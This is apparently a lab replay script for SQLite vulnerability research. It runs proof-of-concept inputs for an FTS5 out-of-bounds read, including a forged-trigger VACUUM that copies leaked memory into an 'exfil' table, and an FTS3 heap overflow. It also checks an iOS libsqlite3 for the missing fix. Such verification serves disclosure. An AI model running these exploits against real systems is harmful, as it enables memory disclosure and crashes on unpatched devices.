#!/bin/sh
# fts5-154742 (wave 25) - replay of the key results.  Lab/static only (no device).
# Needs the lab builds in $BIN (default /tmp/fts5-154742/bin, see build_lab.sh +
# tools/build_fix_control.sh), the venv /tmp/nb-ios-venv + /tmp/nb/ios/libsqlite3.dylib
# for the static check, and ~3.5 GB free in $WORK for part B (SKIP_823=1 skips it).
set -e
HERE=$(cd "$(dirname "$0")" && pwd)
BIN=${BIN:-/tmp/fts5-154742/bin}
WORK=${WORK:-/tmp/fts5-154742/work}
PY=${PY:-/tmp/nb-ios-venv/bin/python}
LIB=${LIBSQLITE:-/tmp/nb/ios/libsqlite3.dylib}
mkdir -p "$WORK" "$HERE/logs"
mkdir -p "$BIN"
for b in sqlite3_353_asan sqlite3_354_asan sqlite3_355_asan sqlite3_355 sqlite3_353_pg; do
  [ -x "$BIN/$b" ] || { echo "missing $BIN/$b (run build_lab.sh)"; exit 2; }
done
cd "$WORK"
echo "== A1. direct forum PoC (CVE-2026-154742) on 3.54.0 / 3.55.0 ASan"
for v in 354 355; do
  set +e
  ASAN_OPTIONS=detect_leaks=0 timeout 60 "$BIN/sqlite3_${v}_asan" --safe :memory: < "$HERE/pocs/cve_2026_154742_forum.sql" > "$HERE/logs/forum_${v}_asan.txt" 2>&1
  rc=$?; set -e
  grep -q "READ of size 130" "$HERE/logs/forum_${v}_asan.txt"
  grep -q "fts5FlushOneHash" "$HERE/logs/forum_${v}_asan.txt"
  echo "   $v ASan rc=$rc: READ 130 in fts5FlushOneHash OK"
done
echo "== A2. non-ASan 3.55.0: leaked block in ft_data (SQL-readable)"
rm -f forum.db
"$BIN/sqlite3_355" forum.db < "$HERE/pocs/cve_2026_154742_forum.sql" > "$HERE/logs/forum_355_nonasan.txt" 2>&1
"$BIN/sqlite3_355" forum.db "SELECT 'ft_data rows:'; SELECT id, length(block) FROM ft_data; SELECT 'block 274877906945:'; SELECT hex(block) FROM ft_data WHERE id=274877906945;" > "$HERE/logs/forum_355_nonasan_block.txt"
grep -q "^274877906945|411$" "$HERE/logs/forum_355_nonasan_block.txt"
echo "   ft_data block 274877906945 = 411 bytes OK"
echo "== A3. forged-trigger VACUUM mount (READONLY main, vacuum_db)"
sh "$HERE/pocs/build_trig154742.sh" "$WORK/trig154742.db" > "$HERE/logs/build_trig154742.txt"
for v in 353 354 355; do
  rm -f "out_trig_$v.db"
  set +e
  ASAN_OPTIONS=detect_leaks=0 timeout 60 "$BIN/sqlite3_${v}_asan" "file:$WORK/trig154742.db?mode=ro" "PRAGMA trusted_schema=ON; VACUUM main INTO 'out_trig_$v.db';" > "$HERE/logs/trig_vac_${v}_asan.txt" 2>&1
  rc=$?; set -e
  grep -q "READ of size 130" "$HERE/logs/trig_vac_${v}_asan.txt"
  grep -q "fts5FlushOneHash" "$HERE/logs/trig_vac_${v}_asan.txt"
  grep -q "fts5SpecialInsert" "$HERE/logs/trig_vac_${v}_asan.txt"
  echo "   $v ASan rc=$rc: READ 130 in fts5FlushOneHash via fts5SpecialInsert OK"
  rm -f "out_trig_$v.db" "out_trig_$v.db-journal"
done
rm -f out_trig.db
"$BIN/sqlite3_355" "file:$WORK/trig154742.db?mode=ro" "PRAGMA trusted_schema=ON; VACUUM main INTO 'out_trig.db';" > "$HERE/logs/trig_vac_355_nonasan.txt" 2>&1
grep -q "malformed" "$HERE/logs/trig_vac_355_nonasan.txt" && { echo "355 non-ASan failed"; exit 1; }
"$BIN/sqlite3_355" out_trig.db "SELECT type,name FROM sqlite_schema ORDER BY rowid; SELECT id, length(block), hex(block) FROM exfil ORDER BY id;" > "$HERE/logs/trig_vac_355_exfil.txt"
grep -q "^274877906945|411|" "$HERE/logs/trig_vac_355_exfil.txt"
echo "   3.55 non-ASan: VACUUM rc=0, out.db valid, exfil has block 274877906945 (411 o) OK"
rm -f out_trig.db
echo "== A4. static check: iOS 27.3 libsqlite3"
if [ -x "$PY" ] && [ -f "$LIB" ]; then
  LIBSQLITE="$LIB" "$PY" "$HERE/tools/check_apple_154742.py" > "$HERE/logs/apple_check_154742.txt" 2>&1
  grep -q "ABSENT in iOS 27.3" "$HERE/logs/apple_check_154742.txt"
  echo "   fts5SegIterNext / _None do not clear bDelete -> fix ABSENT OK"
else
  echo "   skipped (no $PY or $LIB)"
fi
if [ "${SKIP_823:-0}" != 1 ]; then
  FREE=$(df -Pk "$WORK" | awk 'NR==2{print $4}')
  if [ "$FREE" -lt 3500000 ]; then
    echo "== B. skipped (free space ${FREE} kB < 3.5 GB)"
  else
    echo "== B. FTS3/4 8a7ca3df4f (bug 23): 2.00 GiB forged DB -> fts3SegWriterAdd nReq overflow"
    [ -x "$BIN/sqlite3_353_fix" ] || sh "$HERE/tools/build_fix_control.sh" "$BIN" >/dev/null
    sh "$HERE/pocs/build_fts3_823.sh" "$WORK" >/dev/null
    cp fts3_823.db t823.db
    set +e
    ASAN_OPTIONS=detect_leaks=0:allocator_may_return_null=1 timeout 400 "$BIN/sqlite3_353_asan" t823.db "INSERT INTO t(a) VALUES('0');" > "$HERE/logs/fts3_823_run353_asan.txt" 2>&1
    rc=$?; set -e
    grep -q "WRITE of size 2147483362" "$HERE/logs/fts3_823_run353_asan.txt"
    grep -q "fts3SegWriterAdd" "$HERE/logs/fts3_823_run353_asan.txt"
    echo "   3.53.0 ASan rc=$rc: WRITE 2147483362 in fts3SegWriterAdd OK"
    rm -f t823.db t823.db-journal
    cp fts3_823.db t823.db
    set +e
    timeout 120 "$BIN/sqlite3_353_pg" t823.db "INSERT INTO t(a) VALUES('0');" > "$HERE/logs/fts3_823_run353_nonasan.txt" 2>&1
    rc=$?; set -e
    [ "$rc" = 139 ] && echo "   3.53.0 non-ASan rc=139 (SIGSEGV) OK" || { echo "unexpected rc=$rc"; exit 1; }
    rm -f t823.db t823.db-journal
    cp fts3_823.db t823.db
    set +e
    timeout 120 "$BIN/sqlite3_353_fix" t823.db "INSERT INTO t(a) VALUES('0');" > "$HERE/logs/fts3_823_run353_fix.txt" 2>&1
    rc=$?; set -e
    grep -q "database disk image is malformed" "$HERE/logs/fts3_823_run353_fix.txt"
    [ "$rc" = 1 ] && echo "   3.53.0 + upstream guard (8a7ca3d) rc=1 malformed OK" || { echo "unexpected fix rc=$rc"; exit 1; }
    rm -f t823.db t823.db-journal fts3_823.db base_823.db
  fi
fi
echo "run_all OK"
